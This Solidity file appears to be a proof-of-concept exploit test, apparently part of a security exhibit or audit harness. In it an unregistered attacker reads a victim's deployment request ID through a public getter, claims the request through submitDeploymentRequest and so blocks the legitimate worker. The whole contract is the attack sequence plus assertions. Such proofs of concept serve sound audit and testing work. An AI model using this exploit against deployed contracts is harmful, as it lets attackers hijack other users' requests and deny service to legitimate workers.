// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Legitimate worker registration (normal setup).
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        // Request A: legitimate worker successfully claims it before the attack.
        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 reqA = _createRequest(victim, pidA, "proposalA");

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            _claimData(pidA, reqA)
        );
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Request B: victim creates a fresh request; attacker discovers its ID via getter.
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqB = _createRequest(victim, pidB, "proposalB");

        vm.prank(attacker);
        bytes32 discovered = blueprint.getLatestDeploymentRequestID(victim);
        assertEq(discovered, reqB, "getter did not expose victim requestID");

        // Unregistered attacker claims the request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, discovered);

        // Legitimate worker can no longer claim the fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            _claimData(pidB, discovered)
        );
        assertFalse(okAfter, "legitimate claim after attack unexpectedly succeeded");
    }

    function _createRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 req)
    {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "serverURL");
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }
}
